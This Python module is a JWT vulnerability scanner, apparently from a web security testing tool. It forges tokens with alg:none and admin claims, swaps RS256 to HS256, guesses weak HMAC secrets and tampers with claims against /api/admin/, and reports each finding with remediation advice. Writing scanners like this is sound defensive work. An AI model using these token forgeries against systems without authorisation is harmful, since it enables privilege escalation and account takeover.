"""
JWT (JSON Web Token) Advanced Scanner Module
Tests for JWT-specific vulnerabilities beyond basic auth bypass
"""

from typing import List
import base64
import json
from .scanner_base import BaseScanner, ScanResult, Severity


class JWTScanner(BaseScanner):
    """Scanner for advanced JWT vulnerabilities"""

    def scan(self) -> List[ScanResult]:
        """Run JWT scan"""
        results = []

        # Get a JWT token first
        token = self._obtain_jwt_token()

        if not token:
            results.append(self.create_result(
                attack_type='jwt',
                endpoint=self.target_url,
                vulnerable=False,
                severity=Severity.INFO,
                description='No JWT tokens found to test'
            ))
            return results

        self.log(f"Found JWT token: {token[:50]}...")

        # Test various JWT vulnerabilities
        result = self._test_algorithm_confusion(token)
        if result and result.vulnerable:
            results.append(result)

        result = self._test_none_algorithm(token)
        if result and result.vulnerable:
            results.append(result)

        result = self._test_weak_secret(token)
        if result and result.vulnerable:
            results.append(result)

        result = self._test_key_confusion(token)
        if result and result.vulnerable:
            results.append(result)

        result = self._test_jwt_claims_manipulation(token)
        if result and result.vulnerable:
            results.append(result)

        if not results:
            results.append(self.create_result(
                attack_type='jwt',
                endpoint=self.target_url,
                vulnerable=False,
                severity=Severity.INFO,
                description='No JWT vulnerabilities detected (token appears secure)'
            ))

        return results

    def _obtain_jwt_token(self) -> str:
        """Try to obtain a JWT token from the application"""

        # Try login endpoint
        response = self.make_request(
            '/api/auth/',
            method='POST',
            data={'username': 'test', 'password': 'test'}
        )

        if response:
            # Check response for JWT in JSON
            try:
                data = response.json()
                if 'token' in data:
                    return data['token']
                if 'access_token' in data:
                    return data['access_token']
            except:
                pass

            # Check Authorization header in response
            auth_header = response.headers.get('Authorization', '')
            if 'Bearer ' in auth_header:
                return auth_header.replace('Bearer ', '')

        # Try to get from cookies
        response = self.make_request('/')
        if response:
            for cookie_value in response.cookies.values():
                # JWT format: xxx.yyy.zzz
                if cookie_value.count('.') == 2:
                    try:
                        # Validate it's a JWT by decoding header
                        parts = cookie_value.split('.')
                        base64.urlsafe_b64decode(parts[0] + '==')
                        return cookie_value
                    except:
                        continue

        return None

    def _test_algorithm_confusion(self, token: str) -> ScanResult:
        """Test for RS256 to HS256 algorithm confusion"""

        try:
            parts = token.split('.')
            header = json.loads(base64.urlsafe_b64decode(parts[0] + '=='))
            payload = json.loads(base64.urlsafe_b64decode(parts[1] + '=='))

            # Check if using RS256 (asymmetric)
            if header.get('alg') != 'RS256':
                return None

            # Try to change to HS256 and sign with public key
            modified_header = header.copy()
            modified_header['alg'] = 'HS256'

            # Encode modified header
            modified_header_b64 = base64.urlsafe_b64encode(
                json.dumps(modified_header, separators=(',', ':')).encode()
            ).decode().rstrip('=')

            payload_b64 = parts[1]

            # Create token with HS256 (normally would sign with server's public key)
            modified_token = f'{modified_header_b64}.{payload_b64}.fakesignature'

            # Test if server accepts it
            response = self.make_request(
                '/api/user/',
                headers={'Authorization': f'Bearer {modified_token}'}
            )

            if response and response.status_code == 200:
                return self.create_result(
                    attack_type='jwt',
                    endpoint='/api/user/',
                    vulnerable=True,
                    severity=Severity.CRITICAL,
                    description='JWT algorithm confusion (RS256 to HS256) vulnerability',
                    payload=modified_token[:100],
                    evidence='Server accepted RS256->HS256 converted token',
                    recommendation='Always verify JWT algorithm matches expected algorithm. Never allow algorithm to be specified by the token itself. Use algorithm whitelisting.',
                    cwe='CWE-347',
                    owasp='A02:2021 - Cryptographic Failures'
                )

        except:
            pass

        return None

    def _test_none_algorithm(self, token: str) -> ScanResult:
        """Test if server accepts tokens with alg:none"""

        try:
            parts = token.split('.')
            payload = json.loads(base64.urlsafe_b64decode(parts[1] + '=='))

            # Create header with alg:none
            none_header = {
                'alg': 'none',
                'typ': 'JWT'
            }

            # Modify payload to escalate privileges
            payload['role'] = 'admin'
            payload['is_admin'] = True

            # Encode
            header_b64 = base64.urlsafe_b64encode(
                json.dumps(none_header, separators=(',', ':')).encode()
            ).decode().rstrip('=')

            payload_b64 = base64.urlsafe_b64encode(
                json.dumps(payload, separators=(',', ':')).encode()
            ).decode().rstrip('=')

            # JWT with alg:none (no signature)
            none_token = f'{header_b64}.{payload_b64}.'

            # Test if accepted
            response = self.make_request(
                '/api/admin/',
                headers={'Authorization': f'Bearer {none_token}'}
            )

            if response and response.status_code == 200:
                return self.create_result(
                    attack_type='jwt',
                    endpoint='/api/admin/',
                    vulnerable=True,
                    severity=Severity.CRITICAL,
                    description='JWT accepts alg:none (no signature verification)',
                    payload=none_token[:100],
                    evidence='Server accepted unsigned JWT with alg:none',
                    recommendation='Never accept JWTs with alg:none. Always require and verify signatures. Reject tokens without proper algorithm.',
                    cwe='CWE-347',
                    owasp='A02:2021 - Cryptographic Failures'
                )

        except Exception as e:
            self.log(f"Error in none algorithm test: {e}")

        return None

    def _test_weak_secret(self, token: str) -> ScanResult:
        """Test if JWT uses weak secret"""

        weak_secrets = [
            'secret',
            'password',
            '123456',
            'admin',
            'test',
            'key',
        ]

        try:
            import jwt as pyjwt

            for secret in weak_secrets:
                try:
                    # Try to decode with weak secret
                    decoded = pyjwt.decode(token, secret, algorithms=['HS256'])

                    # If successful, secret is weak
                    return self.create_result(
                        attack_type='jwt',
                        endpoint=self.target_url,
                        vulnerable=True,
                        severity=Severity.CRITICAL,
                        description=f'JWT uses weak secret: {secret}',
                        payload=f'Secret: {secret}',
                        evidence=f'Successfully decoded JWT with weak secret',
                        recommendation='Use strong, randomly generated secrets (minimum 256 bits). Never use common words or weak passwords. Store secrets securely.',
                        cwe='CWE-798',
                        owasp='A02:2021 - Cryptographic Failures'
                    )
                except:
                    continue

        except ImportError:
            self.log("PyJWT not available for weak secret testing")

        return None

    def _test_key_confusion(self, token: str) -> ScanResult:
        """Test for public key as secret confusion"""

        # This is a simplified test - in reality would need the actual public key
        try:
            parts = token.split('.')
            header = json.loads(base64.urlsafe_b64decode(parts[0] + '=='))

            if header.get('alg') in ['RS256', 'RS384', 'RS512']:
                # In a real attack, would use the public key as HMAC secret
                # This is a detection test only
                return self.create_result(
                    attack_type='jwt',
                    endpoint=self.target_url,
                    vulnerable=False,
                    severity=Severity.INFO,
                    description='JWT uses asymmetric algorithm (potential key confusion risk)',
                    payload=f'Algorithm: {header.get("alg")}',
                    evidence='Using RS256/384/512 - ensure proper key handling',
                    recommendation='Ensure asymmetric keys are properly managed. Never use public key as HMAC secret. Validate algorithm before verification.',
                    cwe='CWE-347',
                    owasp='A02:2021 - Cryptographic Failures'
                )

        except:
            pass

        return None

    def _test_jwt_claims_manipulation(self, token: str) -> ScanResult:
        """Test if JWT claims can be manipulated"""

        try:
            parts = token.split('.')
            header = json.loads(base64.urlsafe_b64decode(parts[0] + '=='))
            payload = json.loads(base64.urlsafe_b64decode(parts[1] + '=='))

            # Try manipulating claims
            payload['user_id'] = 1  # Try to access admin user
            payload['role'] = 'admin'

            # Re-encode (with invalid signature)
            modified_payload = base64.urlsafe_b64encode(
                json.dumps(payload, separators=(',', ':')).encode()
            ).decode().rstrip('=')

            modified_token = f'{parts[0]}.{modified_payload}.{parts[2]}'

            # Test if server validates signature properly
            response = self.make_request(
                '/api/admin/',
                headers={'Authorization': f'Bearer {modified_token}'}
            )

            # Should get 401/403, not 200
            if response and response.status_code == 200:
                return self.create_result(
                    attack_type='jwt',
                    endpoint='/api/admin/',
                    vulnerable=True,
                    severity=Severity.CRITICAL,
                    description='JWT claims manipulation accepted (signature not verified)',
                    payload='Modified claims: user_id=1, role=admin',
                    evidence='Server accepted modified JWT without proper signature validation',
                    recommendation='Always verify JWT signature before trusting claims. Reject tokens with invalid signatures.',
                    cwe='CWE-347',
                    owasp='A02:2021 - Cryptographic Failures'
                )

        except:
            pass

        return None
